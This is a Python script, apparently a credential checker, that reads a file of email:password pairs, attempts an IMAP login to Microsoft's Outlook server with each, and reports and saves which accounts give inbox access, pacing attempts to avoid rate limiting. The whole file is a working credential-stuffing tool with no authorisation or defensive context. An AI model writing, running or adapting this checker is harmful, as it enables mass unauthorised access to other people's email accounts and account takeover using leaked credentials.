import imaplib
import ssl
import csv
from datetime import datetime
import time

def parse_email_pass_file(filepath):
    """Parse email-pass.txt file and return list of credentials"""
    credentials = []
    try:
        with open(filepath, 'r', encoding='utf-8') as f:
            for line in f:
                line = line.strip()
                if line and ':' in line:
                    parts = line.split(':', 1)
                    if len(parts) == 2:
                        email = parts[0].strip()
                        password = parts[1].strip()
                        credentials.append({'email': email, 'password': password})
    except Exception as e:
        print(f"Error reading file: {e}")
    return credentials

def test_microsoft_inbox_access(email, password):
    """Test if credentials can access Microsoft inbox via IMAP"""
    # Microsoft IMAP server
    imap_server = "outlook.office365.com"
    imap_port = 993
    
    try:
        # Create SSL context
        context = ssl.create_default_context()
        
        # Connect to IMAP server
        mail = imaplib.IMAP4_SSL(imap_server, imap_port, ssl_context=context)
        
        # Attempt login
        mail.login(email, password)
        
        # Select inbox to verify access
        mail.select('INBOX')
        
        # Logout
        mail.logout()
        
        return True, "Success"
    except imaplib.IMAP4.error as e:
        return False, f"IMAP Error: {str(e)}"
    except Exception as e:
        return False, f"Error: {str(e)}"

def main():
    print("=" * 70)
    print("Microsoft Inbox Access Validation")
    print("=" * 70)
    print()
    
    # Parse credentials
    print("Reading credentials from email-pass.txt...")
    credentials = parse_email_pass_file('email-pass.txt')
    total_count = len(credentials)
    print(f"Found {total_count} credentials to test\n")
    
    if total_count == 0:
        print("No credentials found in email-pass.txt")
        return
    
    # Test each credential
    results = []
    success_count = 0
    failed_count = 0
    
    print("Testing inbox access...")
    print("-" * 70)
    
    for idx, cred in enumerate(credentials, 1):
        email = cred['email']
        password = cred['password']
        
        print(f"[{idx}/{total_count}] Testing {email}...", end=' ')
        
        has_access, message = test_microsoft_inbox_access(email, password)
        
        if has_access:
            print("✓ SUCCESS")
            success_count += 1
            status = "SUCCESS"
        else:
            print("✗ FAILED")
            failed_count += 1
            status = "FAILED"
        
        results.append({
            'email': email,
            'status': status,
            'message': message,
            'tested_at': datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        })
        
        # Small delay to avoid rate limiting
        time.sleep(1)
    
    print("-" * 70)
    print()
    
    # Summary
    print("=" * 70)
    print("SUMMARY REPORT")
    print("=" * 70)
    print(f"Total Credentials Tested: {total_count}")
    print(f"Successful Access:        {success_count}")
    print(f"Failed Access:            {failed_count}")
    print(f"Success Rate:             {(success_count/total_count*100):.1f}%")
    print("=" * 70)
    print()
    
    # Save detailed results to CSV
    report_file = 'microsoft_inbox_access_report.csv'
    try:
        with open(report_file, 'w', newline='', encoding='utf-8') as f:
            writer = csv.DictWriter(f, fieldnames=['email', 'status', 'message', 'tested_at'])
            writer.writeheader()
            writer.writerows(results)
        print(f"Detailed report saved to: {report_file}")
    except Exception as e:
        print(f"Error saving report: {e}")
    
    print()
    print(f"**COUNT FOR YOUR BOSS: {success_count} out of {total_count} accounts have Microsoft inbox access**")
    print()

if __name__ == "__main__":
    main()
